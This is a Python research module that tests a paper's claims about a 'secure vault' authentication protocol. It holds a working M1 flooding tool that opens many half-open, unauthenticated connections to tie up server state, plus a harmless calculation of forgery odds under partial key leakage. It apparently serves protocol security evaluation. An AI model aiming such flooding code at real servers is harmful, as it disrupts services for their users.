"""Block B (José Ignacio): M1 flooding DoS and bounded key-leakage analysis.

Two experiments that probe claims the paper makes in Section V:

* ``run_m1_flood`` challenges the "DoS attack is not possible" claim. The paper argues the
  server assigns no resources before authentication, but M1 is plaintext and unauthenticated,
  and answering it forces the server to look the device up, generate a challenge (C1, r1) and
  store pending state while it waits for M3. Flooding M1 therefore does tie up server state.

* ``run_key_leakage_analysis`` quantifies the "side channel" claim. k1 is the XOR of p vault
  keys, so leaking one k1 reveals no individual key; but if an attacker has learned some of the
  vault keys outright, they can forge a response only when all p challenge indices fall inside
  the leaked set. This measures that probability, exactly and by simulation.
"""

import math
import os
import random
import socket
import time
from dataclasses import dataclass, field
from typing import Dict, List

from secure_vault.common.protocol import recv_message, send_message

FLOOD_TIMEOUT_S = 5.0


@dataclass
class M1Flooder:
    """Opens half-open M1 connections and leaves them pending, as a flooding attacker would.

    Each connection sends a plaintext M1 and reads the server's M2, then holds the socket open
    without ever sending M3. Use it as a context manager so every socket is closed on exit::

        with M1Flooder(host, port, "dev-01") as flooder:
            flooder.flood(50)
            ...  # inspect the victim, then let __exit__ tear the sockets down
    """

    target_host: str
    target_port: int
    device_id: str
    timeout: float = FLOOD_TIMEOUT_S
    sockets: List[socket.socket] = field(default_factory=list)
    latencies_s: List[float] = field(default_factory=list)
    challenges_received: int = 0

    def __enter__(self) -> "M1Flooder":
        return self

    def __exit__(self, *_exc: object) -> None:
        self.close()

    def flood(self, count: int) -> "M1Flooder":
        """Open ``count`` half-open M1 connections, recording the M1->M2 latency of each."""
        for _ in range(count):
            self._send_one()
        return self

    def _send_one(self) -> None:
        sock = socket.create_connection((self.target_host, self.target_port), timeout=self.timeout)
        sock.settimeout(self.timeout)
        self.sockets.append(sock)
        session_id = f"flood-{os.urandom(6).hex()}"  # unique: the server rejects reused ids
        start = time.perf_counter()
        send_message(sock, {"type": "M1", "device_id": self.device_id, "session_id": session_id})
        message, _ = recv_message(sock)
        self.latencies_s.append(time.perf_counter() - start)
        if message.get("type") == "M2":
            self.challenges_received += 1

    def metrics(self) -> Dict[str, object]:
        """Attacker-side view: how many challenges the server served, and the latency spread."""
        return {
            "device_id": self.device_id,
            "connections_opened": len(self.sockets),
            "challenges_received": self.challenges_received,
            "mean_latency_ms": 1000 * _mean(self.latencies_s),
            "p95_latency_ms": 1000 * _percentile(self.latencies_s, 95),
            "max_latency_ms": 1000 * (max(self.latencies_s) if self.latencies_s else 0.0),
            "latencies_s": list(self.latencies_s),
        }

    def close(self) -> None:
        for sock in self.sockets:
            try:
                sock.shutdown(socket.SHUT_RDWR)
            except OSError:
                pass
            sock.close()
        self.sockets.clear()


def run_m1_flood(
    target_host: str, target_port: int, device_id: str, count: int = 1000
) -> Dict[str, object]:
    """Flood the server with ``count`` M1 frames and return attacker-side impact metrics.

    The connections are closed before returning. To observe the server's pending-challenge
    table growing (the server-side impact), drive ``M1Flooder`` directly and inspect the
    victim while the connections are still held open.
    """
    with M1Flooder(target_host, target_port, device_id) as flooder:
        flooder.flood(count)
        return flooder.metrics()


@dataclass
class LeakageResult:
    """Per-session forgery probability when an attacker knows some of the vault keys."""

    n: int
    p: int
    leaked_keys: int
    leaked_fraction: float
    p_success_analytic: float       # C(leaked, p) / C(n, p)
    p_success_empirical: float      # Monte-Carlo estimate, as a cross-check
    trials: int
    expected_challenges_until_forgery: float  # 1 / p_success, or inf if impossible


def run_key_leakage_analysis(
    n: int, p: int, leaked_keys: int, trials: int = 20000, seed: int = 0
) -> LeakageResult:
    """Probability that an attacker knowing ``leaked_keys`` of ``n`` vault keys can answer a
    challenge of ``p`` distinct indices (needs every index to be a key it already knows).

    The analytic value is exact; the Monte-Carlo value samples random challenges to confirm it.
    """
    if not 1 <= p <= n:
        raise ValueError("Require 1 <= p <= n.")
    if not 0 <= leaked_keys <= n:
        raise ValueError("Require 0 <= leaked_keys <= n.")

    analytic = math.comb(leaked_keys, p) / math.comb(n, p)

    rng = random.Random(seed)
    known = set(range(leaked_keys))  # the specific indices are irrelevant, so take the first L
    hits = sum(1 for _ in range(trials) if set(rng.sample(range(n), p)) <= known)
    empirical = hits / trials if trials else 0.0

    return LeakageResult(
        n=n,
        p=p,
        leaked_keys=leaked_keys,
        leaked_fraction=leaked_keys / n,
        p_success_analytic=analytic,
        p_success_empirical=empirical,
        trials=trials,
        expected_challenges_until_forgery=(1 / analytic if analytic > 0 else math.inf),
    )


def _mean(values: List[float]) -> float:
    return sum(values) / len(values) if values else 0.0


def _percentile(values: List[float], pct: float) -> float:
    """Nearest-rank percentile; 0.0 for an empty list."""
    if not values:
        return 0.0
    ordered = sorted(values)
    rank = max(1, math.ceil(pct / 100 * len(ordered)))
    return ordered[rank - 1]
